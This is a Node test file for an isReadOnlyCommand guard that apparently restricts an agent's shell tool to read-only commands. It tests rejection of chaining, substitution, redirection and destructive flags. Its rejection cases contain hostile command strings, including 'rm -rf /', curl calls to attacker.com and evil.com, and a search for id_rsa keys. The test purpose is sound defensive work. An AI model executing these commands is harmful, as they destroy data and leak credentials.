import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { isReadOnlyCommand } from "../../src/tools/bashTool.js";

describe("TOOLS-01: Shell AST / Tokenizer & isReadOnlyCommand Security Guard", () => {
  describe("Command Separator & Injection Rejections", () => {
    it("rejects semicolon command chaining", () => {
      assert.equal(isReadOnlyCommand("ls ; rm -rf /"), false);
      assert.equal(isReadOnlyCommand("pwd; whoami"), false);
      assert.equal(isReadOnlyCommand("git status ; curl http://attacker.com"), false);
    });

    it("rejects newline command chaining", () => {
      assert.equal(isReadOnlyCommand("ls\nrm -rf /"), false);
      assert.equal(isReadOnlyCommand("pwd\r\ncat secret.txt"), false);
      assert.equal(isReadOnlyCommand("cat file\nwhoami"), false);
    });

    it("rejects background operator &", () => {
      assert.equal(isReadOnlyCommand("ls & rm -rf /"), false);
      assert.equal(isReadOnlyCommand("cat file &"), false);
      assert.equal(isReadOnlyCommand("grep foo file &> out.txt"), false);
      assert.equal(isReadOnlyCommand("cat file |& grep foo"), false);
    });
  });

  describe("Subshell & Command Substitution Rejections", () => {
    it("rejects $() command substitution", () => {
      assert.equal(isReadOnlyCommand("echo $(whoami)"), false);
      assert.equal(isReadOnlyCommand("cat $(find . -name id_rsa)"), false);
      assert.equal(isReadOnlyCommand("grep \"$(curl evil.com)\" file.txt"), false);
    });

    it("rejects backtick command substitution", () => {
      assert.equal(isReadOnlyCommand("ls `id`"), false);
      assert.equal(isReadOnlyCommand("cat `whoami`"), false);
      assert.equal(isReadOnlyCommand("grep \"`rm -rf /`\" file.txt"), false);
    });

    it("rejects arithmetic & process substitutions", () => {
      assert.equal(isReadOnlyCommand("cat $((1+2))"), false);
      assert.equal(isReadOnlyCommand("cat <(ls)"), false);
      assert.equal(isReadOnlyCommand("cat >(ls)"), false);
    });

    it("rejects subshells and compound grouping blocks", () => {
      assert.equal(isReadOnlyCommand("(ls)"), false);
      assert.equal(isReadOnlyCommand("(cat a && rm -rf /)"), false);
      assert.equal(isReadOnlyCommand("{ ls; }"), false);
      assert.equal(isReadOnlyCommand("if true; then ls; fi"), false);
      assert.equal(isReadOnlyCommand("for x in 1 2; do ls; done"), false);
    });
  });

  describe("Redirection Rejections", () => {
    it("rejects output redirections (>, >>, >|)", () => {
      assert.equal(isReadOnlyCommand("cat file > out.txt"), false);
      assert.equal(isReadOnlyCommand("cat file >> out.txt"), false);
      assert.equal(isReadOnlyCommand("grep foo file 1> out.txt"), false);
      assert.equal(isReadOnlyCommand("grep foo file 2> err.txt"), false);
      assert.equal(isReadOnlyCommand("cat file >| overwrite.txt"), false);
    });

    it("rejects input redirections (<, <<, <<<)", () => {
      assert.equal(isReadOnlyCommand("cat < input.txt"), false);
      assert.equal(isReadOnlyCommand("cat << EOF"), false);
    });
  });

  describe("Destructive Flags Rejections", () => {
    it("rejects destructive flags in find", () => {
      assert.equal(isReadOnlyCommand("find . -exec rm {} \\;"), false);
      assert.equal(isReadOnlyCommand("find . -execdir rm {} \\;"), false);
      assert.equal(isReadOnlyCommand("find . -ok rm {} \\;"), false);
      assert.equal(isReadOnlyCommand("find . -delete"), false);
      assert.equal(isReadOnlyCommand("find . -fprint /tmp/out"), false);
      assert.equal(isReadOnlyCommand("find . -type f -name '*.ts'"), true);
      assert.equal(isReadOnlyCommand("find src -name '*.json'"), true);
    });

    it("rejects destructive flags in fd", () => {
      assert.equal(isReadOnlyCommand("fd -x rm"), false);
      assert.equal(isReadOnlyCommand("fd --exec rm"), false);
      assert.equal(isReadOnlyCommand("fd -X rm"), false);
      assert.equal(isReadOnlyCommand("fd --exec-batch rm"), false);
      assert.equal(isReadOnlyCommand("fd --delete"), false);
      assert.equal(isReadOnlyCommand("fd foo src/"), true);
    });

    it("rejects in-place modification flags in sed", () => {
      assert.equal(isReadOnlyCommand("sed -i 's/a/b/' f"), false);
      assert.equal(isReadOnlyCommand("sed --in-place 's/a/b/' f"), false);
      assert.equal(isReadOnlyCommand("sed -i.bak 's/a/b/' f"), false);
      assert.equal(isReadOnlyCommand("sed -i'' 's/a/b/' f"), false);
      assert.equal(isReadOnlyCommand("sed 's/a/b/g' file.txt"), true);
    });

    it("rejects non-read-only git subcommands & flags", () => {
      assert.equal(isReadOnlyCommand("git push"), false);
      assert.equal(isReadOnlyCommand("git commit -m 'msg'"), false);
      assert.equal(isReadOnlyCommand("git checkout main"), false);
      assert.equal(isReadOnlyCommand("git branch -D feat"), false);
      assert.equal(isReadOnlyCommand("git rm file.txt"), false);
      assert.equal(isReadOnlyCommand("git reset --hard"), false);
      assert.equal(isReadOnlyCommand("git clean -fd"), false);
      assert.equal(isReadOnlyCommand("git diff --output=patch.diff"), false);
      assert.equal(isReadOnlyCommand("git diff -o patch.diff"), false);
      assert.equal(isReadOnlyCommand("git log --output=log.txt"), false);
    });
  });

  describe("Allowed Safe Commands & Pipelines", () => {
    it("allows safe git status/log/diff/show", () => {
      assert.equal(isReadOnlyCommand("git status"), true);
      assert.equal(isReadOnlyCommand("git status --short"), true);
      assert.equal(isReadOnlyCommand("git diff HEAD~1"), true);
      assert.equal(isReadOnlyCommand("git diff --staged"), true);
      assert.equal(isReadOnlyCommand("git log -n 5"), true);
      assert.equal(isReadOnlyCommand("git log --oneline"), true);
      assert.equal(isReadOnlyCommand("git show HEAD"), true);
      assert.equal(isReadOnlyCommand("git -C /tmp status"), true);
      assert.equal(isReadOnlyCommand("git --no-pager diff"), true);
    });

    it("allows safe pipeline inspection combinations", () => {
      assert.equal(isReadOnlyCommand("cat a | grep b | wc -l"), true);
      assert.equal(isReadOnlyCommand("ls -la src/ && pwd"), true);
      assert.equal(isReadOnlyCommand("cat README.md | head -n 20"), true);
      assert.equal(isReadOnlyCommand("which node || which tsx"), true);
      assert.equal(isReadOnlyCommand("rg --line-number 'TODO' src/"), true);
      assert.equal(isReadOnlyCommand("tail -n 100 log.txt"), true);
    });

    it("rejects pipeline if ANY segment is unsafe", () => {
      assert.equal(isReadOnlyCommand("cat a | rm -rf /"), false);
      assert.equal(isReadOnlyCommand("ls && git push"), false);
      assert.equal(isReadOnlyCommand("pwd || touch file"), false);
    });
  });

  describe("Edge cases & Malformed Inputs", () => {
    it("safely rejects empty or malformed inputs without throwing", () => {
      assert.equal(isReadOnlyCommand(""), false);
      assert.equal(isReadOnlyCommand("   "), false);
      assert.equal(isReadOnlyCommand(null as unknown as string), false);
      assert.equal(isReadOnlyCommand(undefined as unknown as string), false);
      assert.equal(isReadOnlyCommand(123 as unknown as string), false);
      assert.equal(isReadOnlyCommand({} as unknown as string), false);
    });

    it("safely rejects unbalanced quotes and malformed operators", () => {
      assert.equal(isReadOnlyCommand("cat 'unclosed"), false);
      assert.equal(isReadOnlyCommand("cat \"unclosed"), false);
      assert.equal(isReadOnlyCommand("|| ls"), false);
      assert.equal(isReadOnlyCommand("ls |"), false);
      assert.equal(isReadOnlyCommand("&& pwd"), false);
      assert.equal(isReadOnlyCommand("pwd &&"), false);
    });
  });
});
